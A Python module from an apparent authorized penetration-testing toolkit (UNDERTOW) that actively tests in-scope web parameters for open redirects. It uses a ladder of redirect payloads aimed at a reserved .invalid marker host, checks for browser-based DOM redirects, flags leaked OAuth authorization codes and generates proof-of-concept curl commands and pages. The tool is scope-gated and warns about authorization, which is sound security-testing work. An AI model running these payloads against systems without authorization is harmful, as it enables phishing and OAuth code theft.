#!/usr/bin/env python3
"""verify/redirect.py -- open-redirect verification against an UNDERTOW
engagement's own recon output.

    python3 verify/redirect.py <engagement_folder> [--timeout 10] [--delay 0.2]
                               [--max-candidates 150] [--no-browser]

Same explicitly-invoked, scope-gated pattern as verify/xss.py, sqli.py,
lfi.py, ssrf.py and ssti.py (see verify/common.py's docstring and CLAUDE.md's
"verify/" section). It sends real redirect payloads at in-scope hosts --
confirm the engagement's authorization covers active exploitation testing
first. Redirects are never followed: no request is ever sent to the marker
host.

Methodology, per scope-gated (url, param) candidate:

  1. Control request: the parameter gets a benign random value. Its
     response (status / Location) is the "no hit" baseline.

  2. Payload ladder, one payload at a time (redirects NOT followed):
       https://utw-redirect-<rand>.invalid/utw-redirect       (absolute)
       //utw-redirect-<rand>.invalid/utw-redirect             (scheme-relative)
       /\\utw-redirect-<rand>.invalid/utw-redirect            (backslash)
     A hit requires a 3xx response whose parsed `Location` header's hostname
     is exactly the random marker host -- never a bare "the body contains
     the value". Confirmation also requires the same Location on an
     identical second request. If the Location also carries an OAuth
     `code` query value, that is recorded (`oauth_code`) -- redirect_uri
     bypass leaking an authorization code is a more severe finding.

  3. DOM redirect tier (browser, when available): for GET candidates whose
     param name looks redirect-ish (url/next/return/redirect_uri/dest/...)
     that the server-side pass did not confirm, a headless Chromium loads
     the page with an in-scope unique marker path as the value, then
     checks for an immediate JS redirect and for anchors/onclick elements
     whose target contains the marker; clicking such an element and seeing
     the browser navigate to the marker path confirms a DOM-based open
     redirect (the server never returns a 3xx). The marker path is on the
     target's own origin, so the browser never leaves scope.

Synthetic `=FUZZ` placeholder params (Stage 6b's gf-triage URLs) are dropped
from the probe request (same shadowing fix as lfi.py/ssrf.py/ssti.py).

Output: Loot/verification/redirect/redirect_verification.txt + .json + an
overview all_findings.html (parameter, evidence, one-click PoC URL), plus
one folder per confirmed finding under Loot/verification/redirect/ with its
own poc.html.
"""
from __future__ import annotations

import argparse
import base64
import html
import json
import random
import re
import shlex
import sys
import time
from pathlib import Path
from urllib.parse import parse_qsl, quote, urlsplit, urlunsplit

import requests

sys.path.insert(0, str(Path(__file__).resolve().parent))
import common  # noqa: E402


REDIRECT_PARAM_RE = re.compile(
    r"^(?:url|uri|redirect|redirect_uri|redirect_url|next|return|returnurl|"
    r"returnto|return_to|dest|destination|continue|r|u|goto|target|link|to)$",
    re.IGNORECASE)


def _rand_token(prefix: str) -> str:
    return prefix + "".join(random.choices("abcdefghijklmnopqrstuvwxyz0123456789", k=10))


def _ladder(host: str) -> list[tuple[str, str]]:
    return [
        ("absolute", f"https://{host}/utw-redirect"),
        ("scheme_relative", f"//{host}/utw-redirect"),
        ("backslash", f"/\\{host}/utw-redirect"),
    ]


def probe_url(cand: "common.Candidate", value: str) -> str:
    """cand.url with `cand.param` set to `value`, dropping other params whose
    value is the synthetic "FUZZ" placeholder (Stage 6b gf-triage scaffolding,
    not real app input)."""
    parts = urlsplit(cand.url)
    pairs = parse_qsl(parts.query, keep_blank_values=True)
    rendered: list[str] = []
    replaced = False
    for k, v in pairs:
        if k == cand.param and not replaced:
            rendered.append(f"{quote(k)}={quote(value, safe='')}")
            replaced = True
        elif k == cand.param:
            continue
        elif v == "FUZZ":
            continue
        else:
            rendered.append(f"{quote(k)}={quote(v, safe='')}")
    if not replaced:
        rendered.append(f"{quote(cand.param)}={quote(value, safe='')}")
    return urlunsplit(parts._replace(query="&".join(rendered)))


def send_probe(session, cand: "common.Candidate", hosts: set[str], value: str,
               timeout: float):
    url = probe_url(cand, value)
    if not common.is_inscope_url(url, hosts):
        return None, "off-scope probe URL"
    try:
        if cand.method == "POST":
            data = {k: (value if k == cand.param else v)
                    for k, v in parse_qsl(urlsplit(url).query, keep_blank_values=True)}
            resp = session.post(cand.url.split("?", 1)[0], data=data, timeout=timeout,
                                allow_redirects=False)
            capture_url = cand.url.split("?", 1)[0]
        else:
            # Redirects are NOT followed: the 3xx + Location IS the signal.
            resp = session.get(url, timeout=timeout, allow_redirects=False)
            capture_url = url
    except (requests.exceptions.RequestException, ValueError) as exc:
        return None, str(exc)
    return {"url": capture_url, "status": resp.status_code,
            "location": resp.headers.get("Location"),
            "text": resp.text, "length": len(resp.content)}, None


def _location_host(location: str | None) -> str | None:
    if not location:
        return None
    try:
        return (urlsplit(location).hostname or "").lower() or None
    except ValueError:
        return None


def _oauth_code_in(location: str | None) -> str | None:
    if not location:
        return None
    try:
        for k, v in parse_qsl(urlsplit(location).query, keep_blank_values=True):
            if k == "code" and v:
                return v
    except ValueError:
        return None
    return None


def build_poc_curl(cand: "common.Candidate", value: str, probe: str) -> str:
    if cand.method == "POST":
        base = cand.url.split("?", 1)[0]
        return (f"curl -sk -i -X POST --data-urlencode "
                f"{shlex.quote(f'{cand.param}={value}')} {shlex.quote(base)}")
    return f"curl -sk -i {shlex.quote(probe)}"


def run_candidate(session, cand: "common.Candidate", hosts: set[str],
                  timeout: float, delay: float) -> dict:
    control_value = _rand_token("utw-redirect-ctl-")
    time.sleep(delay)
    ctrl, err = send_probe(session, cand, hosts, control_value, timeout)
    if err or ctrl is None:
        return {"error": err or "no control response", "attempts": []}
    attempts: list[dict] = [{
        "variant": "control", "payload": control_value, "status": ctrl["status"],
        "location": ctrl.get("location"),
    }]
    marker_host = f"utw-redirect-{_rand_token('')}.invalid"
    for variant, payload in _ladder(marker_host):
        time.sleep(delay)
        res, err = send_probe(session, cand, hosts, payload, timeout)
        if err or res is None:
            attempts.append({"variant": variant, "payload": payload,
                             "error": err or "no response"})
            continue
        location = res.get("location")
        rec = {"variant": variant, "payload": payload, "status": res["status"],
               "location": location}
        attempts.append(rec)
        if not (300 <= res["status"] < 400 and _location_host(location) == marker_host):
            continue
        # Confirmation: identical second request must produce the same
        # marker-host Location.
        time.sleep(delay)
        res2, err2 = send_probe(session, cand, hosts, payload, timeout)
        if err2 or res2 is None:
            continue
        if not (300 <= res2["status"] < 400
                and _location_host(res2.get("location")) == marker_host):
            continue
        rec["reproduced"] = True
        code = _oauth_code_in(location)
        if code:
            rec["oauth_code"] = code
        return {
            "confirmed": True, "verdict": "confirmed_redirect",
            "technique": "http_redirect", "variant": variant,
            "payload": payload, "probe_url": res["url"],
            "location": location, "oauth_code": code,
            "attempts": attempts,
        }
    return {"confirmed": False, "verdict": "no_signal", "attempts": attempts}


# --------------------------------------------------------------- DOM tier

class _DomBrowser:
    """Minimal shared headless-Chromium session for the DOM redirect tier."""

    def __init__(self, timeout_s: float):
        self.timeout_s = timeout_s
        self.driver = None
        self.error = None
        try:
            from selenium import webdriver
            from selenium.webdriver.chrome.options import Options
            from selenium.webdriver.chrome.service import Service
        except ImportError:
            self.error = "selenium not installed"
            return
        chromium = common.find_binary(common.CHROMIUM_BINARIES)
        chromedriver = common.find_binary(common.CHROMEDRIVER_BINARIES)
        if not chromium or not chromedriver:
            self.error = "chromium/chromedriver binary not found"
            return
        opts = Options()
        opts.binary_location = chromium
        opts.add_argument("--headless=new")
        opts.add_argument("--no-sandbox")
        opts.add_argument("--ignore-certificate-errors")
        opts.add_argument("--window-size=1280,900")
        opts.page_load_strategy = "eager"
        try:
            self.driver = webdriver.Chrome(options=opts,
                                           service=Service(executable_path=chromedriver))
            self.driver.set_page_load_timeout(timeout_s)
        except Exception as exc:
            self.driver = None
            self.error = str(exc)

    @property
    def available(self) -> bool:
        return self.driver is not None

    def navigate(self, url: str) -> None:
        try:
            self.driver.get(url)
        except Exception:
            pass

    def current_url(self) -> str:
        try:
            return self.driver.current_url or ""
        except Exception:
            return ""

    def click_marker(self, token: str) -> str | None:
        """Click the first element whose href/onclick mentions the marker
        token; returns a short description of what was clicked, or None."""
        js = """
        const m = arguments[0];
        const els = Array.from(document.querySelectorAll('a[href], area[href], button, [onclick]'));
        for (const el of els) {
          const href = el.getAttribute('href') || '';
          const onclick = el.getAttribute('onclick') || '';
          if (href.includes(m) || onclick.includes(m)) {
            el.click();
            return (el.tagName + ' ' + (href || onclick)).slice(0, 200);
          }
        }
        return null;
        """
        try:
            return self.driver.execute_script(js, token)
        except Exception:
            return None

    def close(self) -> None:
        if self.driver is not None:
            try:
                self.driver.quit()
            except Exception:
                pass
            self.driver = None


def _navigated_to_marker(current_url: str, token: str) -> bool:
    """True only when the browser is actually ON the marker path -- not when
    the marker merely appears in the current request's query string (the
    page we loaded carries ?param=<marker url>, so a substring check on the
    whole URL would always match itself)."""
    try:
        return token in urlsplit(current_url).path
    except ValueError:
        return False


def run_dom_candidate(browser: _DomBrowser, cand: "common.Candidate",
                      hosts: set[str], timeout: float, delay: float) -> dict:
    parts = urlsplit(cand.url)
    token = _rand_token("utw-dom-redirect-")
    marker_url = f"{parts.scheme or 'http'}://{parts.netloc}/{token}"
    test_url = probe_url(cand, marker_url)
    if not common.is_inscope_url(test_url, hosts):
        return {"confirmed": False, "verdict": "no_signal", "attempts": []}
    time.sleep(delay)
    browser.navigate(test_url)
    # 1) JS redirected immediately on page load?
    cur = browser.current_url()
    if _navigated_to_marker(cur, token):
        return {"confirmed": True, "verdict": "confirmed_dom_redirect",
                "technique": "dom_redirect", "variant": "dom_auto_redirect",
                "payload": marker_url, "probe_url": test_url,
                "location": cur, "oauth_code": None, "attempts": []}
    # 2) An element's link target was set to our marker -- click it.
    clicked = browser.click_marker(token)
    if not clicked:
        return {"confirmed": False, "verdict": "no_signal", "attempts": []}
    for _ in range(12):
        time.sleep(0.25)
        cur = browser.current_url()
        if _navigated_to_marker(cur, token):
            return {"confirmed": True, "verdict": "confirmed_dom_redirect",
                    "technique": "dom_redirect", "variant": "dom_location_click",
                    "payload": marker_url, "probe_url": test_url,
                    "location": cur, "oauth_code": None,
                    "attempts": [{"variant": "dom_click", "clicked": clicked,
                                  "final_url": cur}]}
    return {"confirmed": False, "verdict": "no_signal", "attempts": []}


# --------------------------------------------------------------- PoC documents

def build_poc_html(cand: "common.Candidate", row: dict, poc_url: str) -> str:
    host = urlsplit(cand.url).hostname or cand.url
    esc_param = html.escape(cand.param)
    esc_url = html.escape(cand.url)
    esc_curl = html.escape(row["poc_curl"])
    esc_payload = html.escape(row["evidence_payload"])
    esc_location = html.escape(str(row.get("location") or ""))
    dom = row.get("technique") == "dom_redirect"
    if dom:
        description = (
            f"The <code>{esc_param}</code> parameter on {esc_url} is consumed by page "
            "JavaScript to set a navigation target without validation: loading the page with "
            f"<code>{esc_payload}</code> and activating the injected link made a real "
            "headless-Chromium browser navigate to the attacker-supplied URL (no server-side "
            "3xx involved)."
        )
        steps = [
            "Open the PoC URL in a browser (reproduces the page with the marker URL supplied).",
            "Activate the link/button the page wires the parameter into (a click handler "
            "that assigns window.location is the common case).",
            "Observe the browser navigating to the supplied URL.",
        ]
    else:
        description = (
            f"The <code>{esc_param}</code> parameter ({cand.method}) at {esc_url} controls the "
            "redirect target: the server responded with a 3xx whose parsed <code>Location</code> "
            f"hostname is the attacker-supplied marker host (confirmed on an identical second "
            f"request). Observed Location: <code>{esc_location}</code>."
        )
        if row.get("oauth_code"):
            description += (
                " The redirect also carries an OAuth authorization <code>code</code> in the "
                "Location query -- an unvalidated redirect_uri leaks the authorization code "
                "to the attacker's host."
            )
        steps = [
            "Run the PoC command above from a terminal with network access to the target "
            "(reproduces the confirming request; -i shows the 3xx Location header).",
            "Compare the response against a baseline request using the parameter's original value.",
            "Observe the Location header pointing at the supplied marker host (and the OAuth "
            "code in its query when present).",
        ]
    impact = (
        "An attacker can craft links that bounce victims through the trusted application to an "
        "arbitrary external site -- useful for phishing, token/code theft (OAuth redirect_uri "
        "bypass) or bypassing URL allow-lists. Payloads sent to produce this PoC only point at "
        "a reserved .invalid marker host; no request is ever sent to it from this tool."
    )
    poc_block = (
        f"<pre><code>{esc_curl}</code></pre>"
        f"<p>Observed target: <code>{esc_location}</code></p>"
    )
    environment = [
        "curl / a browser",
        f"Target: {html.escape(host)}",
        f"Marker payload: {esc_payload}",
    ]
    return common.render_poc_html(
        title=f"Open Redirect PoC - {host}",
        vuln_type="Open Redirect",
        target=host, source=cand.source, method=cand.method, param=cand.param,
        severity="High" if row.get("oauth_code") else "Medium",
        description=description, impact=impact, poc_block=poc_block,
        steps=steps, environment=environment,
    )


ALL_FINDINGS_CSS = """
:root{color-scheme:light;--bg:#f9f9f7;--surface:#fcfcfb;--text:#0b0b0b;
  --muted:#898781;--border:rgba(11,11,11,.1);--accent:#2a78d6;
  --crit:#d03b3b;--warn:#fab219;--good:#0ca30c}
@media(prefers-color-scheme:dark){:root{color-scheme:dark;--bg:#0d0d0d;
  --surface:#1a1a19;--text:#fff;--muted:#898781;--border:rgba(255,255,255,.1)}}
*{box-sizing:border-box}body{margin:0;background:var(--bg);color:var(--text);
  font-family:system-ui,-apple-system,"Segoe UI",sans-serif;font-size:14px;line-height:1.5}
header{background:var(--surface);border-bottom:1px solid var(--border);
  padding:18px 28px}h1{margin:0;font-size:18px;letter-spacing:.04em}
header .sub{color:var(--muted);font-size:12px;margin-top:2px}
main{max-width:1000px;margin:0 auto;padding:20px 24px 60px}
.stats{color:var(--muted);font-size:12px;margin-bottom:14px}
.card{background:var(--surface);border:1px solid var(--border);border-radius:8px;
  padding:16px 18px;margin-bottom:14px}
.head{display:flex;gap:8px;align-items:center;flex-wrap:wrap;margin-bottom:6px}
.title{font-weight:650;font-size:14px;word-break:break-all;margin:4px 0 2px}
.meta{color:var(--muted);font-size:12px;margin-bottom:6px}
code{background:var(--bg);padding:1px 6px;border-radius:4px;font-size:12px}
.badge{display:inline-flex;padding:2px 8px;border-radius:4px;font-size:10.5px;
  font-weight:700;text-transform:uppercase;background:rgba(12,163,12,.14);color:var(--good)}
.badge.ev{background:rgba(42,120,214,.14);color:var(--accent)}
.payload{background:var(--bg);border:1px solid var(--border);border-radius:6px;
  padding:8px 10px;font-size:12px;overflow-x:auto;white-space:pre-wrap;
  word-break:break-all;margin:6px 0}
.actions{display:flex;gap:8px;flex-wrap:wrap;margin:8px 0}
.btn{display:inline-block;padding:6px 12px;border-radius:6px;border:1px solid var(--border);
  text-decoration:none;color:var(--text);font-size:12.5px}
.btn.primary{background:var(--accent);border-color:var(--accent);color:#fff;font-weight:600}
img.shot{display:block;max-width:100%;border:1px solid var(--border);border-radius:6px;margin-top:8px}
.empty{color:var(--muted);font-style:italic}
"""


def build_all_findings_html(root: Path, rows: list[dict]) -> str:
    confirmed = [r for r in rows if r.get("confirmed")]
    cards: list[str] = []
    for r in confirmed:
        actions = []
        if r.get("poc_url"):
            actions.append(
                f'<a class="btn primary" href="{html.escape(r["poc_url"], quote=True)}" '
                f'target="_blank" rel="noopener">Open PoC URL &rarr;</a>')
        if r.get("poc_html"):
            parts = str(r["poc_html"]).replace("\\", "/").split("/")
            rel = "/".join(parts[-2:]) if len(parts) >= 2 else parts[-1]
            actions.append(f'<a class="btn" href="{html.escape(rel, quote=True)}">PoC page</a>')
        kind = html.escape(str(r.get("technique") or ""))
        ev = html.escape(str(r.get("evidence_name") or ""))
        cards.append(f"""
  <div class="card">
    <div class="head">
      <span class="badge">confirmed</span>
      <span class="badge ev">{kind}</span>
    </div>
    <div class="title">{html.escape(r.get("method", ""))} {html.escape(r.get("url", ""))}</div>
    <div class="meta">parameter <code>{html.escape(str(r.get("param", "")))}</code>
      &middot; source {html.escape(str(r.get("source", "")))} &middot; variant {ev}</div>
    <div class="payload"><code>{html.escape(str(r.get("evidence_payload") or ""))}</code></div>
    <div class="payload"><code>{html.escape(str(r.get("location") or ""))}</code></div>
    <div class="payload"><code>{html.escape(str(r.get("poc_curl") or ""))}</code></div>
    <div class="actions">{"".join(actions)}</div>
  </div>""")
    body = "".join(cards) if cards else '<div class="empty">no confirmed redirect findings</div>'
    return f"""<!doctype html>
<html lang="en"><head><meta charset="utf-8">
<meta name="viewport" content="width=device-width, initial-scale=1">
<title>UNDERTOW — confirmed open redirect findings</title>
<style>{ALL_FINDINGS_CSS}</style></head>
<body>
<header><h1>UNDERTOW — confirmed open redirect findings</h1>
<div class="sub">{html.escape(str(root))}</div></header>
<main>
<div class="stats">{len(confirmed)} confirmed finding(s) of {len(rows)} candidate(s) tested</div>
{body}
</main></body></html>
"""


def _safe_text(s: str) -> str:
    return "".join(c if c in ("\n", "\t") or ord(c) >= 32 else f"\\x{ord(c):02x}" for c in s)


# --------------------------------------------------------------- main

def main() -> int:
    ap = argparse.ArgumentParser(prog="verify/redirect.py", description=__doc__.splitlines()[0])
    ap.add_argument("engagement_folder")
    ap.add_argument("--timeout", type=float, default=10.0)
    ap.add_argument("--delay", type=float, default=0.2)
    ap.add_argument("--max-candidates", type=int, default=150)
    ap.add_argument("--no-browser", action="store_true",
                    help="skip the DOM redirect tier (headless-Chromium window.location checks)")
    args = ap.parse_args()

    root = Path(args.engagement_folder).resolve()
    if not root.is_dir():
        print(f"error: {root} is not a directory", file=sys.stderr)
        return 1

    print("[!] verify/redirect.py sends live redirect payloads at in-scope hosts.")
    print("[!] Confirm this engagement's authorization covers active exploitation")
    print("[!] testing, not just recon, before continuing.\n")

    hosts = common.inscope_hosts(root)
    candidates = common.load_candidates(root, "redirect", hosts)
    if not candidates:
        print("no redirect candidates found (checked Loot/vuln_candidates/redirect.txt, "
              "Loot/x8.txt / Loot/arjun.txt, Loot/params.txt) -- nothing to verify.")
        return 0
    if len(candidates) > args.max_candidates:
        print(f"[*] {len(candidates)} candidates found, capping at --max-candidates "
              f"{args.max_candidates}")
        candidates = candidates[: args.max_candidates]
    else:
        print(f"[*] {len(candidates)} candidates to test")

    session = common.build_session()
    report_rows: list[dict] = []
    row_index_by_cand: dict[int, int] = {}
    finding_index = 0
    server_confirmed_ids: set[int] = set()

    def _add_confirmed(cand, result, index):
        host = urlsplit(cand.url).hostname or cand.url
        finding_dir = common.finding_folder(root, "redirect", index, host, cand.param)
        poc_curl = build_poc_curl(cand, result["payload"], result["probe_url"])
        row = {
            "url": cand.url, "param": cand.param, "method": cand.method,
            "source": cand.source, "confirmed": True,
            "verdict": result["verdict"], "technique": result["technique"],
            "evidence_name": result["variant"],
            "evidence_payload": result["payload"],
            "location": result.get("location"),
            "oauth_code": result.get("oauth_code"),
            "poc_curl": poc_curl,
            "poc_url": result["probe_url"] if cand.method == "GET" else None,
            "screenshot": None, "poc_html": None,
            "attempts": result.get("attempts", []),
        }
        poc_html_path = finding_dir / "poc.html"
        poc_html_path.write_text(build_poc_html(cand, row, result["probe_url"]),
                                 encoding="utf-8")
        row["poc_html"] = str(poc_html_path.relative_to(root)).replace("\\", "/")
        return row

    # ---- phase 1: server-side 3xx redirects
    for i, cand in enumerate(candidates, 1):
        print(f"[{i}/{len(candidates)}] {cand.method} {cand.url[:110]} param={cand.param} "
              f"(source: {cand.source})")
        try:
            result = run_candidate(session, cand, hosts, args.timeout, args.delay)
        except Exception as exc:  # noqa: BLE001 -- one bad target must cost one row
            result = {"error": f"{type(exc).__name__}: {exc}", "attempts": []}
        base_row = {
            "url": cand.url, "param": cand.param, "method": cand.method,
            "source": cand.source, "confirmed": False, "verdict": None,
            "technique": "http_redirect", "evidence_name": None,
            "evidence_payload": None, "location": None, "oauth_code": None,
            "poc_curl": None, "poc_url": None, "screenshot": None, "poc_html": None,
        }
        row_index_by_cand[id(cand)] = len(report_rows)
        if "error" in result and result.get("error"):
            base_row.update(verdict="request_error", error=result["error"])
            print(f"    -> request error: {result['error']}")
            report_rows.append(base_row)
            continue
        if result.get("confirmed"):
            server_confirmed_ids.add(id(cand))
            finding_index += 1
            row = _add_confirmed(cand, result, finding_index)
            report_rows.append(row)
            extra = (f", OAuth code leaked: {result['oauth_code']!r}"
                     if result.get("oauth_code") else "")
            print(f"    -> CONFIRMED ({result['variant']}): Location host = marker host "
                  f"({result['location']!r}){extra}")
            print(f"       PoC: {row['poc_curl']}")
            print(f"       PoC page: {row['poc_html']}")
        else:
            base_row.update(verdict=result.get("verdict") or "no_signal",
                            attempts=result.get("attempts", []))
            report_rows.append(base_row)
            print(f"    -> verdict: {base_row['verdict']}")

    # ---- phase 2: DOM redirect tier (browser)
    dom_candidates = [c for c in candidates
                      if c.method == "GET" and id(c) not in server_confirmed_ids
                      and REDIRECT_PARAM_RE.match(c.param)]
    if dom_candidates:
        browser = None
        if not args.no_browser and common.browser_available():
            browser = _DomBrowser(args.timeout)
            if not browser.available:
                print(f"[*] DOM redirect tier unavailable: {browser.error}")
                browser = None
        elif args.no_browser:
            print("[*] --no-browser: DOM redirect tier skipped")
        if browser is not None:
            print(f"[*] DOM redirect pass over {len(dom_candidates)} redirect-parameter candidate(s)")
            try:
                for cand in dom_candidates:
                    try:
                        result = run_dom_candidate(browser, cand, hosts,
                                                   args.timeout, args.delay)
                    except Exception as exc:  # noqa: BLE001
                        print(f"    [dom] {cand.url} param={cand.param} -> error: "
                              f"{type(exc).__name__}: {exc}")
                        continue
                    if not result.get("confirmed"):
                        continue
                    finding_index += 1
                    row = _add_confirmed(cand, result, finding_index)
                    # The candidate already has a phase-1 no_signal row --
                    # replace it in place so counts stay one row per candidate.
                    if id(cand) in row_index_by_cand:
                        report_rows[row_index_by_cand[id(cand)]] = row
                    else:
                        report_rows.append(row)
                    print(f"    [dom] CONFIRMED ({result['variant']}) on {cand.url} "
                          f"param={cand.param}: browser navigated to {result['location']}")
                    print(f"       PoC: {row['poc_curl']}")
                    print(f"       PoC page: {row['poc_html']}")
            finally:
                browser.close()

    out_dir = root / "Loot" / "verification" / "redirect"
    out_dir.mkdir(parents=True, exist_ok=True)
    out_json = out_dir / "redirect_verification.json"
    out_txt = out_dir / "redirect_verification.txt"
    all_html = out_dir / "all_findings.html"
    out_json.write_text(json.dumps(report_rows, indent=2), encoding="utf-8")
    all_html.write_text(build_all_findings_html(root, report_rows), encoding="utf-8")

    lines = [
        "UNDERTOW verify/redirect.py -- active open-redirect verification",
        f"engagement: {root}",
        f"candidates tested: {len(report_rows)}",
        "",
        "Verdicts: confirmed_redirect (3xx whose parsed Location hostname is the "
        "attacker-supplied random marker host, reproduced on a second identical request; "
        "redirects are never followed) | confirmed_dom_redirect (headless browser: window "
        "assignment from the parameter, clicked/auto-navigated to an in-scope marker path) "
        "| no_signal | request_error.",
        "=" * 70,
        "",
    ]
    for row in report_rows:
        lines.append(f"URL: {row['url']}")
        lines.append(f"  param={row['param']} method={row['method']} source={row['source']}")
        if row.get("error"):
            lines.append(f"  ERROR: {_safe_text(row['error'])}")
            lines.append("")
            continue
        lines.append(f"  verdict: {row['verdict']} ({row.get('technique')})")
        if row.get("confirmed"):
            lines.append(f"  CONFIRMED (variant: {row['evidence_name']}): "
                         f"{_safe_text(row['evidence_payload'])}")
            lines.append(f"  Location / final URL: {_safe_text(str(row.get('location')))}")
            if row.get("oauth_code"):
                lines.append(f"  OAuth code leaked in Location: {row['oauth_code']}")
            lines.append(f"  PoC: {row['poc_curl']}")
            if row.get("poc_url"):
                lines.append(f"  one-click PoC URL: {row['poc_url']}")
            if row.get("poc_html"):
                lines.append(f"  standalone PoC page: {row['poc_html']}")
        for a in row.get("attempts", []):
            if "error" in a:
                lines.append(f"    [{a['variant']}] request error: {_safe_text(a['error'])}")
                continue
            lines.append(f"    [{a['variant']}] payload={_safe_text(str(a.get('payload', '')))} "
                         f"status={a.get('status')} location={a.get('location')}")
        lines.append("")

    out_txt.write_text("\n".join(lines), encoding="utf-8")
    print(f"\nwrote {out_txt}")
    print(f"wrote {out_json}")
    print(f"wrote {all_html}")
    return 0


if __name__ == "__main__":
    sys.exit(main())
